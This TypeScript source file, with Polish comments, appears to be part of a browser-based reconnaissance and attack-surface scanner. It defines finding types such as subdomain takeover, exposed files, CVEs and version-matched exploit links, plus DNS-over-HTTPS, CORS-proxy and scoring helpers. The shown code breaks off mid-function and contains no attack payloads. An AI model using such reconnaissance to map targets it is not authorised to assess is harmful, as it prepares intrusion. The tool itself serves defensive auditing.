type Row = { k: string; v: string; html?: boolean };
type Card = { title: string; rows: Row[] };
type SubdomainHit = {
  name: string; ips: string[]; cname?: string; service?: string; dangling?: boolean; ns?: string[]; wildcard?: boolean;
  cnameChain?: string[]; takeover?: "confirmed" | "suspected" | "service" | "ok"; evidence?: string;
  httpTitle?: string; httpStatus?: string; provider?: string;
};
type CveMeta = {
  id: string; cvss?: number; cvssVector?: string; severity?: string; epss?: number; percentile?: number;
  title?: string; description?: string; cwe?: string; published?: string; refs?: string[];
  kev?: boolean; kevDue?: string; kevAdded?: string; kevRansomware?: string; affected?: string[];
};
type Tech = { name: string; version?: string; category?: string; source: string };
/** Zweryfikowany, bezpośredni link do istniejącego exploita/PoC/modułu MSF (nie strona wyszukiwarki). */
type ExploitLink = { source: string; label: string; url: string; note?: string; versionMatch?: boolean };
type PortSvc = { port: number; service: string; product?: string; version?: string; source?: string };
type PortRisk = "critical" | "high" | "medium" | "low" | "info";
type PortMeta = { service: string; category: string; risk: PortRisk; note: string };
type PageInfo = {
  description?: string; keywords?: string; robots?: string; canonical?: string; lang?: string;
  generator?: string; viewport?: string; theme?: string; ogTitle?: string; ogImage?: string; icon?: string;
  forms: number; passwordForms: number; scripts: number; iframes: number;
  comments: string[]; emails: string[]; endpoints: string[]; assets: string[]; internalLinks: string[]; externalLinks: string[];
  headings?: string[]; jsonLdTypes?: string[]; inlineScripts?: number; eventHandlers?: number;
  inputs?: number; hiddenInputs?: string[]; manifest?: string; sourceMaps?: string[];
  externalScriptHosts?: string[]; metaAuthor?: string; metaRefresh?: string;
  /** Parametry query/JS oraz nazwy pól formularzy (bez wartości) — do testów IDOR/mass assignment/walidacji. */
  params?: string[];
  /** Pliki JS pobrane i przeanalizowane po stronie przeglądarki (same-origin). */
  jsFiles?: Array<{ url: string; bytes: number; endpoints: number; params: number; libs: string[]; sourceMaps: string[]; secrets: number }>;
  /** Biblioteki JS z wersją rozpoznane w treści plików JS. */
  jsLibraries?: string[];
  /** Podstrony tego samego originu przeanalizowane (formularze, pola, endpointy). */
  subpages?: Array<{ url: string; title?: string; forms: number; passwordForms: number; inputs: number; endpoints: number }>;
};
/** Potwierdzona (walidatorem treści) ekspozycja wrażliwej ścieżki/pliku. */
type Exposure = { path: string; severity: "critical" | "high" | "medium" | "low"; title: string; evidence: string; why: string; action: string; source: string };
type TakeoverInfo = {
  host: string; cname?: string; cnameChain?: string[]; service?: string;
  state: "confirmed" | "dangling" | "service" | "ok"; ips: string[]; ns?: string[];
  evidence?: string; httpTitle?: string; httpStatus?: string;
};
type OtxHttpEntry = {
  port: string; title?: string; server?: string; poweredBy?: string; status?: string;
  location?: string; certNames?: string[]; aDomains?: string[]; bodyHints?: string[];
};
type Priority = { severity: "critical" | "high" | "medium" | "low" | "info"; label: string; detail: string; action?: string; links?: string };
type OtxPulseMeta = { id?: string; name: string; author?: string; modified?: string; created?: string; tags: string[]; adversary?: string; malware: string[]; tlp?: string; countries: string[]; iocs?: number; description?: string; attackIds?: string[]; };
type Facts = {
  ip?: string; hostname?: string; ptr?: string;
  country?: string; countryCode?: string; city?: string; region?: string;
  lat?: number; lon?: number; postal?: string;
  asn?: string; asnName?: string; prefix?: string; rir?: string; isp?: string;
  abuse?: string[]; risk?: string[]; riskScore?: number;
  openPorts?: number[]; cves?: string[]; hostnames?: string[];
  reverseIpCount?: number; otxPulses?: number; otxReputation?: number;
  peeringIx?: number; peeringFac?: number; peeringName?: string;
  subdomainCount?: number; domainRegistrar?: string; domainCreated?: string;
  domainExpires?: string; nameservers?: string[];
  networkCidr?: string; allocation?: string; allocationName?: string;
  dnsblListed?: string[]; spamAppears?: number; spamFrequency?: number;
  torRelay?: string;
  epssMax?: number; epssCve?: string; cveDetails?: CveMeta[];
  spfPolicy?: string; spfChecked?: boolean; dmarcPolicy?: string; dmarcChecked?: boolean; dmarcTestMode?: boolean; dmarcInherited?: boolean; dmarcSp?: string; soaRecord?: string; httpRedirects?: string[]; mxRecords?: string[]; mainCname?: string; caaRecords?: string[]; dnssecRecords?: string[]; dkimSelectors?: string[]; emailSecurity?: string;
  certCount?: number; certIssuers?: string[]; certExpired?: number; certWildcard?: number;
  domainAgeDays?: number; domainExpiryDays?: number; dnsProvider?: string;
  takeoverCandidates?: string[]; commonSubdomains?: SubdomainHit[];
  entryPoints?: string[]; riskyServices?: string[]; webUrls?: string[]; externalHosts?: string[];
  robotsDisallow?: string[]; sitemaps?: string[]; securityTxt?: string[];
  bgpOrigins?: string[]; bgpMoas?: boolean; cpes?: string[];
  rdapHandle?: string; rdapName?: string; rdapType?: string;
  ipRangeStart?: string; ipRangeEnd?: string;
  timezone?: string; continent?: string;
  waybackUrls?: string[];
  org?: string; usageType?: string;
  technologies?: Tech[]; portDetails?: PortSvc[];
  httpHeaders?: Record<string, string[]>;
  serverHeader?: string; poweredBy?: string; headerSource?: string;
  edgeProvider?: string; securityHeaderCount?: number;
  httpTitle?: string; httpFinalUrl?: string; httpMethods?: string[];
  securityHeadersFound?: string[]; securityHeadersMissing?: string[]; securityHeaderIssues?: string[]; securityScore?: number;
  cookieIssues?: string[];
  waf?: string;
  srvRecords?: Array<{ service: string; target: string; port: number; priority: number; weight: number }>;
  httpsRecords?: string[]; tlsaRecords?: string[];
  wellKnown?: Array<{ path: string; status: string; detail?: string }>;
  /** Ujawnione wrażliwe ścieżki/pliki potwierdzone treścią (nie SPA fallback). */
  exposures?: Exposure[];
  /** Czy zapytanie DNS o CAA zostało wykonane (false/undefined = brak danych, true + brak rekordów = brak CAA). */
  caaChecked?: boolean;
  /** Sygnatura początku HTML strony głównej — do odrzucania SPA fallback przy analizie podstron. */
  rootHtmlSig?: string;
  zoneTransfer?: string[];
  emailProviders?: string[]; saasServices?: string[];
  tlsLatest?: { issuer?: string; commonName?: string; notBefore?: string; notAfter?: string; names?: string[] };
  cpeCves?: Record<string, string[]>; cpeCveCount?: number;
  /** CVE z CIRCL dopasowane tylko po vendor/produkcie (bez potwierdzenia wersji) — nie mieszaj z cpeCves. */
  productCves?: Record<string, string[]>;
  /** Wyniki OSV.dev dla pakietów open-source (npm/PyPI/Packagist/RubyGems/Maven) z wersją. */
  osvFindings?: Array<{ name: string; version: string; ecosystem: string; pkg: string; id: string; aliases: string[]; cves: string[]; summary?: string; severity?: string; fixed?: string[]; refs?: Array<{ type?: string; url: string }>; published?: string; modified?: string }>;
  osvChecked?: number;
  kevCves?: string[];
  exploitPoCs?: Record<string, ExploitLink[]>;
  /** Zweryfikowane linki do gotowych exploitów/PoC dopasowane do konkretnej aplikacji i wersji (klucz: "nazwa wersja"). */
  versionExploits?: Record<string, ExploitLink[]>;
  pageInfo?: PageInfo;
  internalLinks?: string[];
  externalLinks?: string[];
  htmlEmails?: string[];
  discoveredSubdomains?: string[];
  takeoverDetails?: TakeoverInfo[];
  wildcardDns?: string;
  otxTags?: string[]; otxMalware?: string[]; otxAdversaries?: string[];
  otxPulseDetails?: OtxPulseMeta[];
  otxTypeCounts?: Record<string, number>; otxPulseRange?: string;
  bgpOriginChanges?: number; bgpState?: { announced: number; withdrawn: number; peers: number };
  announcedPrefixCount?: number;
  dnsblCounts?: { listed: number; clear: number; unavailable: number; total: number };
  dnssecOk?: boolean;
  mtaStsFound?: boolean; bimiFound?: boolean;
  spfLookupCount?: number;
  openAdminPanels?: string[];
  baseDomain?: string;
  shodanTags?: string[]; shodanRisks?: string[]; shodanTagDetails?: string[];
  otxHttp?: OtxHttpEntry[]; otxHttpCount?: number; otxFalsePositive?: string[]; otxPopularity?: string;
  otxPassiveCount?: number; otxUrlCount?: number; otxMalwareCount?: number;
  otxCountries?: string[]; otxIndustries?: string[]; otxAuthors?: string[];
  bgpLgOrigins?: string[];
  bgpOriginTimeline?: Array<{ prefix: string; origin: string; start?: string; end?: string }>;
  dnsblListedDetails?: Array<{ target: string; kind: "IP" | "Domena"; name: string; zone: string; severity: string; codes: string[]; meanings: string[] }>;
  dnsblAdvice?: string[];
  bgpPaths?: Array<{ path: string; rrcs: number }>;
  bgpUpstreams?: string[];
  bgpRecent?: { announce: number; withdraw: number; total: number; last?: string; topPaths?: string[]; peers?: number; prefixes?: number; communities?: string[]; flapping?: string[] };
  bgpVisibility?: { probes: number; notSeeing: number; fullTable: number };
  bgpVisibility6?: { probes: number; notSeeing: number; fullTable: number };
  bgpTimeline?: Array<{ origin: string; prefixCount: number; first?: string; last?: string; events: number }>;
  bgpLgPeers?: string[]; bgpLgLatest?: string; bgpLgNextHops?: string[];
  rpkiStatus?: string; rpkiRoas?: string[];
  takeoverVerified?: Array<{ host: string; service?: string; evidence: string }>;
  subdomainGroups?: Array<{ key: string; hosts: string[] }>;
  nsProviderGroups?: Array<{ provider: string; hosts: string[] }>;
  subdomainRisk?: { score: number; label: string };
  headerFindings?: string[]; infoDisclosure?: string[]; corsIssues?: string[]; uncommonHeaders?: string[]; corsEnabled?: boolean;
  sriIssues?: string[]; mixedContent?: string[]; formFindings?: string[]; cacheControl?: string;
  htmlSecrets?: string[]; htmlMetaExtra?: string[]; pageFindings?: string[];
  xRobotsTag?: string; reportingHeaders?: string[]; charset?: string; compression?: string; passwordFormCacheIssue?: string;
  eolStatus?: Array<{ name: string; version: string; cycle?: string; supported: boolean; eol?: string; days?: number; latest?: string }>;
  otxRelated?: Array<{ label: string; count: number; sample: string[] }>;
  wpChecks?: Array<{ kind: "plugin" | "theme"; slug: string; detected: string; latest?: string; lastUpdated?: string; tested?: string; outdated?: boolean }>;
  bgpOriginHolders?: Array<{ origin: string; holder?: string }>;
  portActions?: string[];
  surfaceScore?: number; surfaceGrade?: string;
  scanDelta?: string; scanNewKev?: string[]; scanScoreDelta?: number;
  dnsblScore?: number;
  urlscanScans?: number; urlscanTech?: string[]; urlscanServers?: string[]; urlscanHosts?: string[];
  /** Porty niestandardowe zaobserwowane w historycznych URL-ach URLScan (wskazówka, nie potwierdzenie otwartego portu). */
  urlscanPorts?: Array<{ port: number; scheme: string; count: number }>;
  greynoise?: { classification?: string; name?: string; noise?: boolean; riot?: boolean; lastSeen?: string; link?: string };
  kevFeedCount?: number;
  _countryVotes?: Record<string, number>;
  _asnVotes?: Record<string, number>;
  _cityVotes?: Record<string, number>;
  _geoSources?: number;
};
const CONFIG = {
  TIMEOUT_MS: 8000,
  CVE_LIMIT: 15,
  CVE_DETAIL_LIMIT: 2,
  CPE_CVE_LIMIT: 3,
  JINA_TIMEOUT_MS: 7000,
};
const $ = <T extends HTMLElement>(sel: string) => document.querySelector(sel) as T;
function isIP(s: string): boolean {
  return /^\d{1,3}(\.\d{1,3}){3}$/.test(s) || (/^[0-9a-fA-F:]+$/.test(s) && s.includes(":"));
}
function esc(value: unknown): string {
  return String(value ?? "").replace(/[&<>"']/g, (ch) => ({
    "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;",
  }[ch] as string));
}
function linkHtml(url: string, label: string): string {
  return `<a class="ext" href="${esc(url)}" target="_blank" rel="noopener noreferrer">${esc(label)}</a>`;
}
function upsertRow(card: Card, key: string, value: string, html = false) {
  const existing = card.rows.find(row => row.k === key);
  if (existing) { existing.v = value; existing.html = html; return; }
  card.rows.push({ k: key, v: value, html });
}
function sevBadge(severity: "critical" | "high" | "medium" | "low" | "info"): string {
  const label: Record<string, string> = { critical: "KRYTYCZNY", high: "WYSOKI", medium: "ŚREDNI", low: "NISKI", info: "INFO" };
  return `<span class="badge ${severity}">${label[severity]}</span>`;
}
function surfaceGradeOf(score: number): { grade: string; label: string } {
  if (score >= 80) return { grade: "F", label: "bardzo duża powierzchnia ataku" };
  if (score >= 60) return { grade: "E", label: "duża powierzchnia ataku" };
  if (score >= 40) return { grade: "D", label: "podwyższona powierzchnia ataku" };
  if (score >= 20) return { grade: "C", label: "umiarkowana powierzchnia ataku" };
  if (score >= 8) return { grade: "B", label: "niewielka powierzchnia ataku" };
  return { grade: "A", label: "niska powierzchnia ataku" };
}
function flagEmoji(cc?: string): string {
  if (!cc || cc.length !== 2) return "";
  const A = 0x1F1E6;
  const a = "A".charCodeAt(0);
  const u = (c: string) => c.toUpperCase().charCodeAt(0) - a;
  if (u(cc[0]) < 0 || u(cc[0]) > 25 || u(cc[1]) < 0 || u(cc[1]) > 25) return "";
  return String.fromCodePoint(A + u(cc[0]), A + u(cc[1]));
}
const ISO2_TO_NAME: Record<string, string> = {
  AD:"Andorra",AE:"United Arab Emirates",AF:"Afghanistan",AL:"Albania",AM:"Armenia",AO:"Angola",
  AR:"Argentina",AT:"Austria",AU:"Australia",AZ:"Azerbaijan",BA:"Bosnia and Herzegovina",BD:"Bangladesh",
  BE:"Belgium",BG:"Bulgaria",BH:"Bahrain",BR:"Brazil",BY:"Belarus",CA:"Canada",CH:"Switzerland",
  CL:"Chile",CN:"China",CO:"Colombia",CY:"Cyprus",CZ:"Czechia",DE:"Germany",DK:"Denmark",DZ:"Algeria",
  EE:"Estonia",EG:"Egypt",ES:"Spain",FI:"Finland",FR:"France",GB:"United Kingdom",GE:"Georgia",
  GR:"Greece",HK:"Hong Kong",HR:"Croatia",HU:"Hungary",ID:"Indonesia",IE:"Ireland",IL:"Israel",
  IN:"India",IQ:"Iraq",IR:"Iran",IS:"Iceland",IT:"Italy",JP:"Japan",KE:"Kenya",KR:"South Korea",
  KW:"Kuwait",KZ:"Kazakhstan",LB:"Lebanon",LT:"Lithuania",LU:"Luxembourg",LV:"Latvia",MA:"Morocco",
  MD:"Moldova",MX:"Mexico",MY:"Malaysia",NG:"Nigeria",NL:"Netherlands",NO:"Norway",NZ:"New Zealand",
  PH:"Philippines",PK:"Pakistan",PL:"Poland",PT:"Portugal",QA:"Qatar",RO:"Romania",RS:"Serbia",
  RU:"Russia",SA:"Saudi Arabia",SE:"Sweden",SG:"Singapore",SI:"Slovenia",SK:"Slovakia",TH:"Thailand",
  TR:"Turkey",TW:"Taiwan",UA:"Ukraine",US:"United States",UZ:"Uzbekistan",VN:"Vietnam",ZA:"South Africa",
};
const NAME_TO_ISO2: Record<string, string> = Object.fromEntries(
  Object.entries(ISO2_TO_NAME).map(([cc, n]) => [n.toUpperCase(), cc])
);
NAME_TO_ISO2["UNITED STATES OF AMERICA"] = "US";
NAME_TO_ISO2["USA"] = "US";
NAME_TO_ISO2["UK"] = "GB";
NAME_TO_ISO2["GREAT BRITAIN"] = "GB";
NAME_TO_ISO2["CZECH REPUBLIC"] = "CZ";
NAME_TO_ISO2["POLSKA"] = "PL";
NAME_TO_ISO2["NIEMCY"] = "DE";
NAME_TO_ISO2["ROSJA"] = "RU";
NAME_TO_ISO2["THE NETHERLANDS"] = "NL";
NAME_TO_ISO2["HOLLAND"] = "NL";
NAME_TO_ISO2["SOUTH KOREA"] = "KR";
NAME_TO_ISO2["REPUBLIC OF KOREA"] = "KR";
NAME_TO_ISO2["VIET NAM"] = "VN";
NAME_TO_ISO2["RUSSIAN FEDERATION"] = "RU";
NAME_TO_ISO2["KOREA, REPUBLIC OF"] = "KR";
function countryCodeOf(raw?: unknown): string | undefined {
  if (raw == null) return undefined;
  const s = String(raw).trim();
  if (!s || s === "—" || s === "-" || s.toLowerCase() === "unknown") return undefined;
  if (/^[A-Za-z]{2}$/.test(s)) return s.toUpperCase();
  if (/^[A-Za-z]{3}$/.test(s)) {
    const map3: Record<string, string> = {
      POL:"PL", DEU:"DE", USA:"US", GBR:"GB", FRA:"FR", NLD:"NL", RUS:"RU", UKR:"UA",
      CZE:"CZ", SVK:"SK", AUT:"AT", CHE:"CH", ITA:"IT", ESP:"ES", SWE:"SE", NOR:"NO",
      FIN:"FI", DNK:"DK", BEL:"BE", IRL:"IE", PRT:"PT", HUN:"HU", ROU:"RO", BGR:"BG",
      GRC:"GR", TUR:"TR", CHN:"CN", JPN:"JP", KOR:"KR", IND:"IN", BRA:"BR", CAN:"CA",
      AUS:"AU", NZL:"NZ", SGP:"SG", HKG:"HK", ARE:"AE", SAU:"SA", ISR:"IL", ZAF:"ZA",
    };
    return map3[s.toUpperCase()];
  }
  return NAME_TO_ISO2[s.toUpperCase()];
}
function countryLabel(code?: string, name?: string): string {
  const cc = countryCodeOf(code) || countryCodeOf(name);
  const nm = name || (cc ? ISO2_TO_NAME[cc] : undefined) || code || "";
  if (!cc && !nm) return "";
  return `${flagEmoji(cc)} ${nm}${cc ? ` (${cc})` : ""}`.trim();
}
function expandIPv6(ip: string): string | null {
  const addr = ip.split("%")[0].toLowerCase();
  if (!addr.includes("::")) {
    const g = addr.split(":");
    if (g.length !== 8) return null;
    return g.map(x => x.padStart(4, "0")).join("");
  }
  const parts = addr.split("::");
  if (parts.length !== 2) return null;
  const head = parts[0] ? parts[0].split(":") : [];
  const tail = parts[1] ? parts[1].split(":") : [];
  const missing = 8 - head.length - tail.length;
  if (missing < 1) return null;
  const g = [...head, ...Array(missing).fill("0"), ...tail];
  if (g.length !== 8) return null;
  return g.map(x => x.padStart(4, "0")).join("");
}
function cymruOriginName(ip: string): string | null {
  if (ip.includes(":")) {
    const hex = expandIPv6(ip);
    return hex ? hex.split("").reverse().join(".") + ".origin6.asn.cymru.com" : null;
  }
  if (/^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) return ip.split(".").reverse().join(".") + ".origin.asn.cymru.com";
  return null;
}
function uniq<T>(values: T[]): T[] { return Array.from(new Set(values)); }
const MULTI_LEVEL_SUFFIXES = ["co.uk", "org.uk", "ac.uk", "gov.uk", "com.pl", "net.pl", "org.pl", "gov.pl", "com.au", "net.au", "org.au", "co.jp", "co.nz", "co.za", "com.br", "com.tr", "com.cn", "com.hk", "com.sg", "co.il", "com.mx", "com.ar", "co.kr", "com.tw"];
function baseDomainOf(host: string): string {
  const clean = String(host || "").toLowerCase().replace(/\.$/, "");
  const labels = clean.split(".").filter(Boolean);
  if (labels.length <= 2) return clean;
  const last2 = labels.slice(-2).join(".");
  if (MULTI_LEVEL_SUFFIXES.includes(last2)) return labels.slice(-3).join(".");
  return last2;
}
function randomLabel(): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let out = "oc";
  for (let i = 0; i < 12; i++) out += alphabet[Math.floor(Math.random() * alphabet.length)];
  return out;
}
function pushUnique(list: string[] | undefined, add: string[]): string[] {
  return uniq([...(list || []), ...add.filter(Boolean)]);
}
function isHttpPort(port: number): boolean {
  return [80, 443, 3000, 5000, 8000, 8080, 8081, 8088, 8090, 8443, 8888, 9000, 9443, 10000].includes(port);
}
function isTlsPort(port: number): boolean {
  return [443, 465, 636, 993, 995, 5061, 8443, 9443].includes(port);
}
function parseCspPolicy(policy: string): Map<string, string[]> {
  const directives = new Map<string, string[]>();
  for (const part of policy.split(";")) {
    const tokens = part.trim().split(/\s+/).filter(Boolean);
    if (!tokens.length) continue;
    const name = tokens.shift()!.toLowerCase();
    directives.set(name, uniq([...(directives.get(name) || []), ...tokens]));
  }
  return directives;
}
function securityGrade(score: number): { grade: string; label: string } {
  if (score >= 90) return { grade: "A", label: "bardzo dobra" };
  if (score >= 75) return { grade: "B", label: "dobra" };
  if (score >= 55) return { grade: "C", label: "przeciętna" };
  if (score >= 35) return { grade: "D", label: "słaba" };
  return { grade: "E", label: "bardzo słaba" };
}
/** Permisywny SPF: +all (PASS), ?all (NEUTRAL) lub brak mechanizmu all (domyślnie neutralny). */
const spfPolicyPermissive = (p?: string): boolean => !!p && /^(?:PASS|NEUTRAL|brak mechanizmu all)/i.test(p);
/** Brak rekordu DMARC (potwierdzony odczytem DNS) lub polityka wyłączająca egzekwowanie. */
const dmarcPolicyWeak = (f: Facts): boolean => f.dmarcTestMode === true || f.dmarcPolicy === "brak" || (!!f.dmarcPolicy && /^none/i.test(f.dmarcPolicy));
const SEVERITY_RANK: Record<"critical" | "high" | "medium" | "low" | "info", number> = {
  critical: 0, high: 1, medium: 2, low: 3, info: 4,
};
function asNum(v: unknown): number | undefined {
  if (typeof v === "number" && Number.isFinite(v)) return v;
  if (typeof v === "string" && v.trim() && !Number.isNaN(Number(v))) return Number(v);
  return undefined;
}
function asStr(v: unknown): string | undefined {
  if (v == null) return undefined;
  const s = String(v).trim();
  return s && s !== "—" && s !== "null" && s !== "undefined" ? s : undefined;
}
function extractAsn(raw: unknown): string | undefined {
  if (raw == null) return undefined;
  const m = String(raw).match(/(?:AS)?\s*(\d{1,10})\b/i);
  return m ? m[1] : undefined;
}
function first<T>(...vals: T[]): T | undefined {
  for (const v of vals) {
    if (v === undefined || v === null) continue;
    if (typeof v === "string" && !v.trim()) continue;
    return v;
  }
  return undefined;
}
// Per-scan in-flight/dedupe caches: many phases query the same DNS name or page
// (e.g. base domain, subdomain HTTP checks), so reuse the first response instead
// of waiting for a duplicate request. Cleared at the start of every scan.
const scanCache = {
  json: new Map<string, Promise<any | null>>(),
  text: new Map<string, Promise<string | null>>(),
  jina: new Map<string, Promise<string | null>>(),
  doh: new Map<string, Promise<any | null>>(),
};
function resetScanCaches() {
  scanCache.json.clear();
  scanCache.text.clear();
  scanCache.jina.clear();
  scanCache.doh.clear();
}
async function fetchWithTimeout(url: string, timeoutMs = CONFIG.TIMEOUT_MS, init?: RequestInit): Promise<Response> {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), timeoutMs);
  try { return await fetch(url, { ...init, signal: ctl.signal }); }
  finally { clearTimeout(timer); }
}
async function fetchJsonUncached(url: string, init?: RequestInit): Promise<any | null> {
  try {
    const res = await fetchWithTimeout(url, CONFIG.TIMEOUT_MS, init);
    if (!res.ok) return null;
    const ct = res.headers.get("content-type") || "";
    if (ct.includes("json") || ct.includes("javascript") || !ct) return await res.json();
    const txt = await res.text();
    try { return JSON.parse(txt); } catch { return null; }
  } catch { return null; }
}
async function getJson(url: string, init?: RequestInit): Promise<any | null> {
  const method = (init?.method || "GET").toUpperCase();
  if (method !== "GET" || init?.body) return fetchJsonUncached(url, init);
  const accept = init?.headers ? JSON.stringify(init.headers) : "";
  const key = `${url}|${accept}`;
  let pending = scanCache.json.get(key);
  if (!pending) {
    pending = fetchJsonUncached(url, init);
    scanCache.json.set(key, pending);
  }
  return pending;
}
async function fetchTextUncached(url: string, timeoutMs: number): Promise<string | null> {
  try {
    const res = await fetchWithTimeout(url, timeoutMs);
    if (!res.ok) return null;
    return await res.text();
  } catch { return null; }
}
async function getText(url: string, timeoutMs = CONFIG.TIMEOUT_MS): Promise<string | null> {
  const key = `${url}|${timeoutMs}`;
  let pending = scanCache.text.get(key);
  if (!pending) {
    pending = fetchTextUncached(url, timeoutMs);
    scanCache.text.set(key, pending);
  }
  return pending;
}
async function readResponsePrefix(response: Response, maxBytes = 65_536): Promise<string> {
  if (!response.body) return "";
  const reader = response.body.getReader();
  const chunks: Uint8Array[] = [];
  let length = 0;
  try {
    while (length < maxBytes) {
      const { value, done } = await reader.read();
      if (done || !value) break;
      const chunk = value.subarray(0, Math.max(0, maxBytes - length));
      chunks.push(chunk);
      length += chunk.length;
      if (chunk.length < value.length) break;
    }
  } finally {
    await reader.cancel().catch(() => {});
  }
  const bytes = new Uint8Array(length);
  let offset = 0;
  for (const chunk of chunks) { bytes.set(chunk, offset); offset += chunk.length; }
  return new TextDecoder().decode(bytes);
}
function parseHttpHeaderBlocks(raw: string): Array<{ status: string; headers: Record<string, string[]> }> {
  const blocks: Array<{ status: string; headers: Record<string, string[]> }> = [];
  let current: { status: string; headers: Record<string, string[]> } | undefined;
  for (const line of raw.split(/\r?\n/)) {
    const status = /^HTTP\/\S+\s+(\d{3})(?:\s+(.*))?$/i.exec(line.trim());
    if (status) {
      current = { status: `HTTP ${status[1]}${status[2] ? ` ${status[2]}` : ""}`, headers: {} };
      blocks.push(current);
      continue;
    }
    if (!current) continue;
    const header = /^([^:\s]+):\s*(.*)$/.exec(line);
    if (header) (current.headers[header[1].toLowerCase()] ||= []).push(header[2].trim());
  }
  return blocks;
}
async function mapLimit<T, R>(items: T[], limit: number, fn: (item: T, index: number) => Promise<R>): Promise<R[]> {
  const results = new Array<R>(items.length);
  let next = 0;
  const workers = Array.from({ length: Math.max(1, Math.min(limit, items.length || 1)) }, async () => {
    while (true) {
      const i = next++;
      if (i >= items.length) return;
      try { results[i] = await fn(items[i], i); }
      catch { results[i] = undefined as R; }
    }
  });
  await Promise.all(workers);
  return results;
}
const PROXY_FAILURE_RE = /^(?:error|too many requests|rate limit|quota|api count exceeded|valid key required|cache failure|bad gateway|upstream|invalid url|forbidden|request failed)/i;
/** Pobiera treść przez darmowe proxy CORS (AllOrigins RAW + Codetabs równolegle); zwraca pierwszy wynik spełniający walidator treści. */
async function fetchProxiedMatch(
  url: string,
  accept: (body: string) => boolean,
  timeoutMs = 4500,
  maxBytes = 131_072,
): Promise<{ body: string; source: string } | null> {
  const proxies = [
    { source: "AllOrigins RAW", url: `https://api.allorigins.win/raw?url=${encodeURIComponent(url)}` },
    { source: "Codetabs Proxy", url: `https://api.codetabs.com/v1/proxy?quest=${encodeURIComponent(url)}` },
  ];
  const attempt = async (proxy: { source: string; url: string }): Promise<{ body: string; source: string } | null> => {
    try {
      const resp = await fetchWithTimeout(proxy.url, timeoutMs, {
        method: "GET", credentials: "omit",
        headers: { Accept: "text/html,application/json,text/plain,application/javascript,*/*;q=0.5" },
      });
      if (!resp.ok) { await resp.body?.cancel().catch(() => {}); return null; }
      const body = await readResponsePrefix(resp, maxBytes);
      if (!body || body.trim().length < 2 || PROXY_FAILURE_RE.test(body.trim().slice(0, 120))) return null;
      if (!accept(body)) return null;
      return { body, source: proxy.source };
    } catch { return null; }
  };
  return new Promise(resolve => {
    let pending = proxies.length;
    let settled = false;
    for (const proxy of proxies) {
      attempt(proxy).then(result => {
        pending--;
        if (!settled && result) { settled = true; resolve(result); }
        else if (!settled && pending === 0) { settled = true; resolve(null); }
      }).catch(() => {
        pending--;
        if (!settled && pending === 0) { settled = true; resolve(null); }
      });
    }
  });
}
async function doh(name: string, type: string): Promise<any | null> {
  if (!String(name || "").trim()) return null;
  const key = `${type}:${name.toLowerCase()}`;
  const cached = scanCache.doh.get(key);
  if (cached) return cached;
  const query = `name=${encodeURIComponent(name)}&type=${encodeURIComponent(type)}`;
  // Race both public resolvers: the first valid answer wins, so a slow or
  // rate-limited resolver no longer delays every DNS lookup in the scan.
  const google = getJson(`https://dns.google/resolve?${query}`).then(d => d ? { ...d, _resolver: "Google Public DNS" } : null);
  const cloudflare = getJson(`https://cloudflare-dns.com/dns-query?${query}`, { headers: { accept: "application/dns-json" } }).then(d => d ? { ...d, _resolver: "Cloudflare DNS (awaryjnie)" } : null);
  const pending = new Promise<any | null>(resolve => {
    let remaining = 2;
    let fallback: any = null;
    const settle = (value: any) => {
      remaining--;
      if (value && [0, 3].includes(Number(value.Status))) { resolve(value); return; }
      if (!fallback && value) fallback = value;
      if (remaining <= 0) resolve(fallback);
    };
    google.then(settle, () => settle(null));
    cloudflare.then(settle, () => settle(null));
  });
  scanCache.doh.set(key, pending);
  return pending;
}
function txtValues(response: any): string[] {
  return (response?.Answer || [])
    .filter((a: any) => Number(a.type) === 16)
    .map((a: any) => decodeTxtData(a.data))
    .filter(Boolean);
}
function decodeTxtData(raw: unknown): string {
  return String(raw || "")
    .replace(/^"|"$/g, "")
    .replace(/"\s+"/g, "")
    .replace(/\\"/g, '"')
    .replace(/\\\\/g, "\\");
}
function daysSince(dateStr?: string): number | undefined {
  if (!dateStr) return undefined;
  const t = Date.parse(dateStr);
  if (Number.isNaN(t)) return undefined;
  return Math.max(0, Math.round((Date.now() - t) / 86400000));
}
function daysUntil(dateStr?: string): number | undefined {
  if (!dateStr) return undefined;
  const t = Date.parse(dateStr);
  if (Number.isNaN(t)) return undefined;
  return Math.round((t - Date.now()) / 86400000);
}
function findRegistrar(entities: any[] | undefined): string | undefined {
  for (const e of entities || []) {
    if ((e.roles || []).includes("registrar")) {
      const vcard = e?.vcardArray?.[1];
      const fn = Array.isArray(vcard) ? vcard.find((x: any) => Array.isArray(x) && x[0] === "fn") : null;
      if (fn?.[3]) return String(fn[3]);
    }
    const nested = findRegistrar(e.entities);
    if (nested) return nested;
  }
  return undefined;
}
function vote(obj: Record<string, number> | undefined, key: string): Record<string, number> {
  const o = obj || {};
  o[key] = (o[key] || 0) + 1;
  return o;
}
function voteCountry(f: Facts, codeOrName?: unknown, name?: unknown) {
  const cc = countryCodeOf(codeOrName) || countryCodeOf(name);
  if (!cc) return;
  f._countryVotes = vote(f._countryVotes, cc);
  if (!f.countryCode) f.countryCode = cc;
  const nm = asStr(name) || ISO2_TO_NAME[cc];
  if (nm && !f.country) f.country = nm;
}
function voteAsn(f: Facts, a?: unknown) {
  const n = extractAsn(a);
  if (!n) return;
  f._asnVotes = vote(f._asnVotes, n);
  if (!f.asn) f.asn = `AS${n}`;
}
function voteCity(f: Facts, city?: unknown) {
  const c = asStr(city);
  if (!c || c.length > 80) return;
  f._cityVotes = vote(f._cityVotes, c);
  if (!f.city) f.city = c;
}
function consensus(votes?: Record<string, number>): { top?: string; count: number; total: number; others: Array<[string, number]> } {
  if (!votes) return { count: 0, total: 0, others: [] };
  const entries = Object.entries(votes).sort((a, b) => b[1] - a[1] || a[0].localeCompare(b[0]));
  const total = entries.reduce((s, [, c]) => s + c, 0);
  return { top: entries[0]?.[0], count: entries[0]?.[1] || 0, total, others: entries.slice(1) };
}
function applyConsensus(f: Facts) {
  const cv = consensus(f._countryVotes);
  if (cv.top) {
    f.countryCode = cv.top;
    f.country = ISO2_TO_NAME[cv.top] || f.country;
  }
  const av = consensus(f._asnVotes);
  if (av.top) f.asn = `AS${av.top}`;
  const city = consensus(f._cityVotes);
  if (city.top) f.city = city.top;
}
function addRisk(f: Facts, ...flags: (string | undefined)[]) {
  const extra = flags.filter((x): x is string => !!x);
  if (!extra.length) return;
